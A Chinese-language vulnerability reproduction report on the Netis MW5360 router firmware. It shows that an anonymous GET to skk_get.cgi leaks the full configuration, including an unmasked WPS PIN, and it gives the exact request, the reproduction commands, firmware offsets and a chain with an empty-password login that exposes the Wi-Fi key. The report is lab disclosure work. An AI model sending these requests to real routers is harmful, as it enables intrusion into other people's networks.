# VULN-mw5360-13-unauth-config-disclosure —— Netis MW5360 V1.0.1.7563 未授权读取整机配置（含 WPS PIN）（复现报告）

## 1. 结论

**复现结果：PASS**

`skk_get.cgi` 在 `IGD_CGI_FUN_MAP` 里是 `flags == 2` 的免登录表项，任何不带 Cookie 的匿名请求都能
调用。它的 `app` 参数被忽略/回退后，`loop_get`（0x413400）把整机配置序列化成一个约 18.9 KB 的
JSON 返回：本次实测一条匿名 `GET /cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState`
返回 **18880 字节、1045 个键值对**，响应开头是 `"login_flag":"0"`（未登录）。

响应里包含厂商标注为敏感、但**未被掩码**的 `wscPin`（WPS PIN，8 位数字，本次 `08834652`，6 个
wlan 各一份），而 `wscEnabled` 默认是 `1`（WPS 开启）。同一条响应里 `wpaPsk`、`password`、
`ddnsPassword`、`ftpPassword`、`pppPassword` 等密码字段被厂商刻意置空（掩码逻辑只匹配
`password`/`Password`/`wpaPsk`/`wscPsk` 这几个子串，`wscPin` 不在其中），说明厂商确实做了
"未登录就别看凭据"的处理，但漏掉了 WPS PIN。响应同时给出 SSID（base64）、MAC、DHCP 范围、
LAN 子网、远程管理端口表、DDNS、NTP、防火墙/QoS 等完整配置。

- 证据：`evidence/VULN-mw5360-13-unauth-config-disclosure.pcap`
- 帧数：26
- sha256：`3bd09cc8c4c4be1a04182464570a0fe48ac5cd778b29db951606277a8da6106b`
- nonce：`RV-9c56e0d1c6931550be4db33b`（PCAP 原始字节中出现 1 次 = 请求头 `X-Repro-Nonce`）
- CVSS 3.1：`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` = **7.5 High**
  机密性 High 的依据是 WPS PIN：WPS 打开时该 PIN 是 WPS 注册（Enrollee 用 AP 的 PIN 入网）
  所需的凭据，等于绕过 WiFi 口令拿到 WPA PSK；整机配置的泄露是附加暴露。
  **保留意见**：若把 WPS PIN 视为"印在设备标签上、非秘密"，同一响应的其余配置属 C:L，
  分值会降到 5.3。本条按前者计。

## 2. 前置条件与边界

- 出厂默认 MIB（镜像刚启动、未做任何配置）。
- `skk_get.cgi` 是 flags==2 的公共表项（`IGD_GetCgiHandler` 0x407900 的 `flags & 2` 分支直接放行），
  所以不依赖 `VULN-mw5360-11` 的 flags==1 旁路，也不依赖任何 session / cookie。
- 实测 WPS 默认开启（`wscEnabled":"1"`，6 个 wlan 都是），`wscRegistrarEnabled":"1"`，
  `wscMethod":"3"`；`wscPin` 每次容器启动都会变（本轮三次启动分别看到 84969095 / 51183196 /
  08834652），即按启动随机生成，不是固定值。
- 边界：本条**没有**实际用这个 PIN 去跑 WPS 注册（实验室容器没有 WiFi 射频，qemu 用户态
  里没有可被 WPS 注册的 AP）。因此"用 PIN 拿到 WPA PSK"是按 WSC 协议语义推导的攻击链，
  本条的**动态证据**只到"匿名请求能拿到 PIN + 全量配置"这一步。
- 边界：响应里的口令字段在 `login_flag==0` 时被掩码；但 `login_flag` 可以通过
  `VULN-mw5360-12`（空口令登录）拿到会话后变 1 —— 在另一个容器里实测，带 session 的
  同一请求会把 `wpaPsk` 和 `password` 以 Base64 形式原样返回（`wpaPsk` 里是我们先前设置的
  `LeakTestPsk-2026`，`password` 是管理员口令的 Base64）。这部分不在本条 pcap 里，也不计
  入本条的分值。
- 未测试：其他 getter 表项（`skk_get.cgi` 的 `app` 值在这个镜像里不影响输出）、其他 CGI
  （`skk_survey.cgi`/`skk_spec.cgi` 等）的同类泄露。

## 3. 复现环境

- 镜像：`netis-mw5360:1.0.1.7563`（tag 自发现），digest
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
- 固件：`netis.cgi.mips` sha256
  `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
- 启动：`docker run -itdP --name mw5360_auth <image>`（只发布 80/tcp），本轮端口 `56243`
- 观测：宿主机 `lo0` 抓包（`tcp port 56243`），PoC 走 127.0.0.1，禁用 HTTP 代理。

## 4. 可重跑步骤

```bash
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'netis-mw5360:1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_auth "$IMG"
PORT=$(docker port mw5360_auth 80/tcp | sed 's/.*://')
# 等 /login.html 返回 200 后：
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH
cd /Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563
bash /Users/xuan/SEC/yixuan_skills/vul/kit/scripts/repro-verify.sh \
    poc/vuln-mw5360-13-unauth-config-disclosure.py \
    --target http://127.0.0.1:$PORT \
    --cve VULN-mw5360-13-unauth-config-disclosure \
    --iface lo0 --capture-port $PORT --max-secs 30 --json
```

这条 PoC 没写状态，任何容器都能跑；同 nonce 复跑：

```bash
bash /Users/xuan/SEC/yixuan_skills/vul/kit/scripts/repro-verify.sh \
  poc/vuln-mw5360-13-unauth-config-disclosure.py --target http://127.0.0.1:$PORT2 \
  --cve VULN-mw5360-13-unauth-config-disclosure --nonce RV-9c56e0d1c6931550be4db33b \
  --update-manifest
```

## 5. 判定依据

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-13-unauth-config-disclosure.pcap`，26 帧，sha256 见 §1
- `tshark -r ... -Y 'http.request' -T fields -e frame.number -e http.request.method -e http.request.uri -e http.cookie`：

```
5  GET  /cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState   (http.cookie 为空)
```

- `tshark -r ... -Y 'http.response' -T fields -e frame.number -e http.response.code`：帧 23 → 200
- nonce `RV-9c56e0d1c6931550be4db33b` 在 PCAP 原始字节中出现 1 次（`X-Repro-Nonce` 请求头）
- 整个会话只有这一个 HTTP 请求，没有 Cookie、没有登录动作。

### 5.2 PoC 断言（`repro-verify.sh --json` 判 PASS，exit_code=0）

```
[PASS] context: no cookie sent and response reports login_flag=0
[PASS] leak: unauthenticated skk_get returns the full config JSON (>=900 key/value pairs)
          -> len=18880 key_value_pairs=1045 distinct_keys=460
[PASS] leak: non-empty 8-digit WPS PIN exposed (wscPin)
          -> wscPin=08834652 occurrences=6
[PASS] leak: WPS enabled by default in the same response (wscEnabled=1)   -> wscEnabled=1
[PASS] leak: SSID (base64) and MAC addresses exposed
          -> ssid[0]=<base64 of SSID> nic0Addr=00:e0:4c:81:96:c1
[PASS] control: vendor redacts password-bearing fields (wpaPsk/password/...) for anonymous callers
          -> blank credential fields=['ddnsPassword','ftpPassword','password','pppPassword','wpaPsk'] count=10
```

### 5.3 关键响应字节（匿名请求，无 Cookie）

```
HTTP/1.1 200 OK
{"login_flag":"0","firstSetup":"0","model":"MW5360","vender":"RUSSIA",...
  "wscPin":"08834652","wscEnabled":"1",...          (6 份，每个 wlan 一份)
  "ssid":"<base64>", "nic0Addr":"00:e0:4c:81:96:c1", "nic1Addr":"00:e0:4c:81:96:c2",
  "wpaPsk":"", "password":"", "ddnsPassword":"", "ftpPassword":"", "pppPassword":"" ...
```

完整响应 18880 字节 / 1045 个键值对。

### 5.4 静态依据（`netis.cgi.mips`，MIPS32-LE，base 0x400000）

- `IGD_CGI_FUN_MAP`（0x43a8c0）：`skk_get.cgi -> skk_get 0x413720`，**flags == 2**；
  `IGD_GetCgiHandler` 0x407900 里 `flags & 2` 直接 `return handler`（免登录）。
- `skk_get` 0x413720 → 找 `app` 表 → `loop_get` 0x413400 输出整机 JSON。
- 掩码逻辑（0x411550 起）：读全局 `login_flag`（0x440ac0）；
  - `login_flag != 0` → 走 0x411650：`Base64encode(value)` 后原样打印；
  - `login_flag == 0` → 依次 `strstr(field_name, "password")`（0x4269fc）、
    `strstr(field_name, "Password")`（0x426a08）、`strstr(field_name, "wpaPsk")`（0x426a14）、
    `strstr(field_name, "wscPsk")`（0x426a1c）命中则跳到 0x4116c0，打印空字符串（再用
    memset 过的缓冲）。
  - `wscPin` 不在上面四个子串里 → 匿名请求下照样输出。
- 因此：厂商的「未登录遮凭据」名单里没有 WPS PIN。`wpaPsk`/`password` 之类都被遮了，
  与 PoC 第 6 项对照一致。

## 6. 对照表

| 步骤 | 请求 | 结果 | 说明 |
|---|---|---|---|
| 匿名上下文 | `GET skk_get.cgi?...app=routerState`（无 Cookie） | `"login_flag":"0"` | 确认未登录 |
| 泄露 | 同上 | 18880 字节 / 1045 键值对 | 整机配置全量返回 |
| 泄露 | 同上 | `"wscPin":"08834652"` ×6 | WPS PIN 未被掩码 |
| 泄露 | 同上 | `"wscEnabled":"1"` | WPS 默认开启 |
| 泄露 | 同上 | `ssid`（base64）、`nic0Addr` / `nic1Addr` | SSID / MAC 泄露 |
| 对照 | 同上 | `"wpaPsk":""`, `"password":""`, `"ddnsPassword":""` … | 厂商确实会遮它认识的凭据字段；`wscPin` 不在名单里 |
| 边界（另一容器，不进本条 pcap） | 同上 + `Cookie: session=<登录后 session>` | `login_flag":"1"`，`wpaPsk`/`password` 以 Base64 原样返回 | 掩码可被"未登录 → 登录"这一跳绕过；不在本条分值内 |

## 7. 没测的部分 / 边界

- 没有真的做 WPS 注册（容器没有 WiFi 射频），所以"用 PIN 换 WPA PSK"是协议语义推导，不是实测。
- `wscPin` 的生成方式没反编译到；只观察到三次容器启动值都不同（按启动随机）。
- 只测了 `skk_get.cgi` 这一个 getter 入口；其它免登录 CGI 未逐一排查。
- 未在 WAN 侧测可达性（容器只映射 80/tcp 到宿主）。
- 未评估 `app` 参数是否在真机版本上有区别（本镜像里所有 `app` 值输出都一样）。

## 8. 参考

- PoC：`poc/vuln-mw5360-13-unauth-config-disclosure.py`
- 证据：`evidence/VULN-mw5360-13-unauth-config-disclosure.pcap`
- 相邻条目：`VULN-mw5360-11-unauth-passwd-change`（skk_set 未授权写口令）、
  `VULN-mw5360-12-empty-password-login`（空口令登录发 session）
